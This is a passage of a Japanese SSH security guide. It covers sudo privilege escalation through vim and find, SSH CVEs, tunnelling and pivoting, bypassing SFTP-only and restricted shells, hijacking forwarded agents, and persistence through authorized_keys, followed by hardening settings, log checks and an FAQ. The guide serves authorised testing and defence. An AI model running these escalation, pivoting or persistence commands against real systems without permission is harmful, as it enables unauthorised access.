AiIHkxPSI0NzYiIHgyPSIyODAiIHkyPSI1MTQiIHN0cm9rZT0iI2ZmMDEwMyIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93UmVkKSIvPgogIDxyZWN0IHg9IjI0IiB5PSI1MTYiIHdpZHRoPSI1MTIiIGhlaWdodD0iODMiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZjAxMDMiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTU0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjI0IiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmYwMTAzIj41LiBSb290PC90ZXh0PgogIDx0ZXh0IHg9IjI4MCIgeT0iNTgwIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE5IiBmb250LXdlaWdodD0iNDAwIiBmaWxsPSIjZmZmZmZmIj7jgZ3jga7jg5fjg63jgrDjg6njg6DjgYzjgrfjgqfjg6vjgpLplovjgY88L3RleHQ+Cjwvc3ZnPgo=)

中に入ったら、sudoで実行できるものを確認します:

```bash
sudo -l

# vimがパスワードなしで許可されている場合
sudo vim -c ':!/bin/bash'

# findがパスワードなしで許可されている場合
sudo find /etc/passwd -exec /bin/bash \;
```

`vim`も`find`も、ほかのプログラムを起動できます。sudoがそれらをrootとして実行するなら、開かれるシェルもrootになります。`id`の応答は`uid=0(root)`になるはずです。

### 弱い鍵と証明書

Debianで見つかったOpenSSLの不具合（CVE-2008-0166）では、予測可能な鍵が生成されていました。鍵の種類は限られており、公開のアーカイブに収集されています。古い`authorized_keys`でそのような鍵を見つけた場合、対応する秘密鍵はすでに用意された状態で入手できます。影響を受けるのは、非常に古いシステムや、一度も更新されていない機器です。

一方で、一部の企業では**SSH証明書**を使っています。社内の認証局が署名した鍵で、特定のユーザーに対して有効です。証明書を見つけたら、誰に対して有効かを確認してください:

```bash
ssh-keygen -L -f user_key-cert.pub
ssh -o CertificateFile=user_key-cert.pub -i user_key user@server
```

`Principals`の項目には、接続できるユーザーが並びます。`Valid`は有効期限です。認証局の鍵を盗んだ人は、誰に対しても自分で証明書に署名できてしまいます。

## 確認すべきSSHの脆弱性

認証情報なしで侵入できる欠陥はまれです。バージョンとプログラムで見分けてください。「SSH」はOpenSSHだけではないためです:

| 脆弱性 | 影響を受けるもの | 可能になること |
| --- | --- | --- |
| CVE-2024-6387（regreSSHion） | OpenSSH 8.5p1から9.7p1まで（OpenBSDを除く） | ログインなしでrootとしてコードを実行できます。タイミングに依存し、非常に多くの試行が必要です |
| CVE-2024-3094（xz） | 公開されたxz 5.6.0と5.6.1 | ライブラリ`liblzma`にバックドアが仕込まれていました |
| CVE-2025-32433 | `27.3.3`、`26.2.5.11`、`25.3.2.20`より前のErlang/OTPのSSHサーバー | 認証情報なしでコマンドを実行できます |
| CVE-2018-10933 | 0.7.6と0.8.4より前の`libssh` | 認証なしでアクセスできます |
| CVE-2023-48795（Terrapin） | 9.6より前のOpenSSHなど | 通信を仲介する攻撃者が、接続の最初のメッセージを削除できます。実際の影響は小さいです |
| CVE-2023-38408 | 9.3p2より前の`ssh-agent` | エージェントを悪意のあるサーバーに転送した人のPCでコードが実行されます |

`libssh`とErlangはOpenSSHではありません。バナーで見分けられます。実際のテストでregreSSHionを報告する場合は、パッケージのバージョンで判断します。本番サーバーで試すと接続を占有し、管理者が締め出される可能性があります。

## SSHトンネルとポートフォワーディング：内部サービスへの到達

SSHのセッションでは、ほかの通信も転送できます。これが**ポートフォワーディング**（ポートの転送）です。管理者にとっては便利ですが、攻撃者にとってはピボッティング（侵害したマシンを踏み台に、ほかのマシンへ到達すること）になります。

| オプション | ポートが開く場所 | 使う場面 |
| --- | --- | --- |
| `-L` | 自分のPC | サーバーからしか見えない特定のサービスに接続したいとき |
| `-R` | サーバー | サーバーに届いた通信を、自分のPCに転送したいとき |
| `-D` | 自分のPC上のSOCKSプロキシ | 内部ネットワーク全体を対象にしたいとき |
| `-J` | どこにも開かない | 中継サーバーを経由して別のサーバーに接続するとき |

```bash
# ローカル：サーバーのポート8080の管理画面を自分のPCで開く
ssh -N -L 8080:localhost:8080 user@server

# リモート：サーバーのポート9000が自分のPCのポート22に届く
ssh -N -R 9000:localhost:22 user@server

# ダイナミック：ポート1080のSOCKSプロキシ
ssh -N -D 1080 user@server
proxychains nmap -sT -Pn <INTERNAL_IP>

# ジャンプ：1台目のサーバーを経由して2台目へ
ssh -J user@bastion user@internal
```

`-N`はターミナルを開きません。`-f`はすべてをバックグラウンドで実行します。`-L`を使うと、`localhost`は自分のPCではなく、サーバー自身を指します。これが最もよくあるミスです。SOCKSプロキシを通るのは完全なTCP接続だけなので、Nmapでは`-sT`と`-Pn`が必要になり、スキャンは遅くなります。`-R`で開いたポートは、管理者が`GatewayPorts`を有効にしていない限り、サーバー自身からしか応答しません。

`-w`を使えば、本格的なVPNも作れます。ただしサーバー側で`PermitTunnel`が必要で、これは初期状態では無効になっています。

### SSHFS：リモートのフォルダを自分のフォルダのように開く

**SSHFS**は、SSH経由でサーバーのフォルダを自分のコンピューターのフォルダに接続します。サーバーには何もインストールする必要がなく、SFTPを受け付けていれば十分です。

```bash
sudo apt install sshfs
mkdir -p ~/mnt

sshfs user@server:/remote/dir ~/mnt

# 終わったら
fusermount3 -u ~/mnt
```

許可を得たテストでは、自分のPCのツールでパスワードや鍵を探せるので便利です。防御側の方は、SFTPだけに制限されたユーザーでも、権限で見える範囲のものはすべて読めてしまう点を覚えておいてください。

### 「SFTPのみ」のユーザーでもトンネルは開ける

多くのサーバーでは、顧客に対してファイル転送しかできないユーザーを、`ForceCommand internal-sftp`の設定で提供しています。当社の検証環境では、通常のコマンドは拒否されます:

```text
This service allows sftp connections only.
```

それでも、同じユーザーで`ssh -N -L 9000:localhost:8080 user@server`を使うと、内部のパネルを開くことができました。`ForceCommand`はコマンドを遮断しますが、トンネルは遮断しません。テストで「SFTPしか使えないから役に立たない」と思える認証情報を見つけたら、捨てる前にこの方法を試してください。

### 制限されたシェルから抜け出す

ユーザーのシェルが制限されているため、接続できても使えるコマンドが少ないことがあります。接続時に別のシェルを指定してみてください:

```bash
ssh user@server -t /bin/sh
ssh user@server -t "bash --noprofile"
```

2つ目の方法は、制限がよく書かれている起動ファイルを読み込まないようにするものです。`ForceCommand`でサーバー側から制限されている場合は、うまくいきません。

## セッションを乗っ取る：エージェント、追加された鍵、Kerberos

SSHエージェントは、すでにロックを解除した鍵をメモリに保持しています。`ssh -A`を使うと、管理者はエージェントを転送した状態でサーバーに入り、そこから次のサーバーへ接続できます。そのサーバーのrootは、セッションが開いている間、鍵を見ることなくエージェントを利用できます:

```bash
# 侵害したサーバー上のrootから
ls -l /tmp/ssh-*/agent.*
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-XXXX/agent.1234 ssh user@server
```

`ssh-add -l`は読み込まれた鍵を一覧表示します。最後の行は、管理者になりすまして別のマシンに接続するものです。新しいバージョンでは、エージェントのファイルを`~/.ssh/agent`に置く場合があります。管理者が`-A`の代わりに`-J`を使っていれば、中継サーバーには盗めるものが残りません。

後で再びアクセスするには、`~/.ssh/authorized_keys`に1行追加するだけで済みます。その行は自分の公開鍵です。ユーザーのパスワードを変更しても、この行は消えません。テストでこれを行うのは、合意で定められている場合に限ります。記録を残し、終了時に必ず削除してください。

ドメインに参加しているLinuxマシンを含むWindowsネットワークでは、SSHがKerberos（Active Directoryのチケット方式の認証）を受け付けることがあります。有効なチケットがあれば、パスワードはもう必要ありません:

```bash
kinit <user>
ssh -o GSSAPIAuthentication=yes <user>@<host.fqdn>
```

マシンの完全修飾名（IPアドレスではなく）が必要です。また、時刻がドメインコントローラーと揃っている必要があります。

## SSHを守る方法：設定、確認、ログ

最も効果が大きい対策は、パスワードによるアクセスを閉じることです。これで総当たり、パスワードスプレー、初期認証情報による侵入をまとめて防げます。先に鍵でログインできることを確認し、その間は現在のセッションを開いたままにしてください。そのうえで、`/etc/ssh/sshd_config.d/`内のファイルに次を記述します:

```text
PermitRootLogin no
PubkeyAuthentication yes
PasswordAuthentication no
KbdInteractiveAuthentication no
AllowUsers admin deploy
MaxAuthTries 3
LogLevel VERBOSE
```

`admin deploy`は自分のユーザー名に置き換えてください。一覧にないユーザーは接続できなくなります。コードによる二要素認証を使う場合は、`KbdInteractiveAuthentication`を有効にしたままにし、`AuthenticationMethods publickey,keyboard-interactive`で両方を要求してください。

> **Ubuntuの落とし穴。** OpenSSHは、ほとんどのオプションで**最初に読み込まれた値**を採用します。`sshd_config.d`内のファイルは`sshd_config`より先に読み込まれます。そこに`PasswordAuthentication yes`があると（多くのクラウドサーバーでは`50-cloud-init.conf`が設定しています）、メインファイルに書いた`no`は効果がありません。当社の検証環境でも、実際にそうなりました。

そのため、ファイルの内容を鵜呑みにせず、サーバーが実際に使っている設定を確認してください:

```bash
sudo sshd -t
sudo sshd -T | grep -i passwordauthentication
sudo systemctl restart ssh.service
```

2行目が`passwordauthentication yes`と返した場合は、先に読み込まれるファイルを探してください。

### 強すぎるトンネルと鍵を制限する

- **SFTPユーザー**：`ForceCommand internal-sftp`の近くに`DisableForwarding yes`を追加します。これでトンネルも使えなくなります。
- **スクリプト用の鍵**：`authorized_keys`に記述する鍵の前に、`restrict`と許可するコマンドを書きます。例は`command="/usr/local/bin/backup.sh",restrict`です。盗まれても実行できるのはそのコマンドだけになります。検証環境では、トンネルも拒否されました。
- **エージェント**：`-A`の代わりに`-J`を使い、不要な場所では`AllowAgentForwarding no`を設定します。
- **その他のユーザーのトンネル**：ユーザーがシェルを持っている場合、`AllowTcpForwarding no`の効果は限定的です。独自のプログラムを持ち込めてしまうためです。

### ログで確認すべきこと

Ubuntuでは、メッセージはシステムのログに記録されます:

```bash
sudo journalctl -fu ssh.service
```

```text
Failed password for lab from 127.0.0.1 port 54758 ssh2
Accepted password for lab from 127.0.0.1 port 54774 ssh2
Accepted publickey for lab from 127.0.0.1 port 38164 ssh2: ED25519 SHA256:kT0WRqwAiV/Uasw+RD3ADV2NlVl9kRPIRwsqbMU7+mg
```

- **同じアドレスからの多数の`Failed password`の後に`Accepted`**：総当たりが成功した可能性もあれば、入力を間違えたユーザーの場合もあります。アドレス、時刻、回数を確認し、除外できるまではそのアカウントを侵害済みとして扱ってください。
- **知らないフィンガープリントを持つ`Accepted publickey`**：`ssh-keygen -l -f`の許可された鍵と照合してください。余分な鍵は、開けたままの扉になります。
- **1つのアドレスから多数のユーザーへの試行**：パスワードスプレーです。アカウント単位のロックでは止められません。

Fail2banはこれらのメッセージを読み取り、執拗な試行を行う相手をブロックします。パスワード認証を残す必要があるサーバーや、PerSourcePenaltiesのないOpenSSHを使うサーバーでは有効です。SSHを別のポートに移すとボットからのアクセスは減りますが、フルスキャンでは見つかります。これは防御ではなく、整理の一手段として考えてください。ポート22へは、VPNか既知のアドレスからだけ届くようにするのが望ましいです。

## SSHに関するよくある質問

### SSHのデフォルトポート番号は何ですか？

TCPのポート22です。ポートを変える場合に最も一般的なのは2222で、`ssh -p 2222 user@server`のように指定します。別のポートが`SSH-2.0`と応答するなら、そこもSSHです。

### Windowsで使えるSSHソフトは何ですか？

標準で入っているものが使えます。PowerShellを開いて`ssh`と入力してください。PuTTYやBitviseは、ウィンドウで操作したい場合や、接続先をクリック一つで保存したい場合に使います。PuTTYは独自の鍵形式を使い、拡張子は`.ppk`です。

### SSHでファイルをコピーするにはどうすればいいですか？

`scp`を使います。先にコピー元、次にコピー先を指定します。例は`scp report.txt user@TARGET_IP:/tmp/`です。フォルダの場合は`-r`を追加します。SFTPは対話的に同じ作業を行い、同じポートと認証情報を使います。

### スマートフォンからSSHを使えますか？

はい。クライアントとして動作するアプリを使えば可能です。AndroidではTermuxが使えます。パッケージ`openssh`をインストールし、コンピューターと同じように`ssh user@server`と入力します。iPhoneとiPadでは、SSHクライアントを備えたアプリが必要です。逆に、SSHでiPhoneに入ることはAppleが想定していません。可能なのは、脱獄（iOSの保護機能を取り除くこと）されたiPhoneだけです。

### 「Permission denied (publickey)」が出るのはなぜですか？

サーバーが鍵しか受け付けておらず、手元の鍵がどれも合っていないためです。ユーザー名、`-i`で指定した鍵、`authorized_keys`の権限を確認してください。`ssh -v user@server`を使うと、クライアントがどの鍵を試しているかが分かります。

### 「Connection refused」が出るのはなぜですか？

サーバーには届いていますが、そのポートでは応答するものがないためです。SSHが停止しているか、別のポートで待ち受けているか、ファイアウォールが拒否しています。サーバー上で`sudo systemctl status ssh.service`を使って確認し、`-p`で正しいポートを指定して再試行してください。コマンドが止まったまま時間切れになる場合は、たいていファイアウォールがパケットを破棄しているか、アドレスが間違っています。

### SSH接続はなぜ危険なのですか？

公開されたSSHは常に攻撃の対象になるため、危険性は設定次第で大きく変わります。鍵のみで認証し、ソフトウェアを最新に保ち、rootでのログインを禁止すればリスクは大幅に下がります。ただし、公開されたサービスが標的であることに変わりはありません。可能であれば、VPN経由でのみ届くようにしてください。パスワード認証を有効にしたままだと、自動化された試行が絶え間なく届き、弱いアカウントが1つあれば、サーバーを失うことになります。

## 出典

- [OpenSSH: Security](https://www.openssh.com/security.html)
- [OpenSSH server - Ubuntu Server documentation](https://documentation.ubuntu.com/server/how-to/security/openssh-server/)
- [Get started with OpenSSH Server for Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/administration/openssh/openssh_install_firstuse)
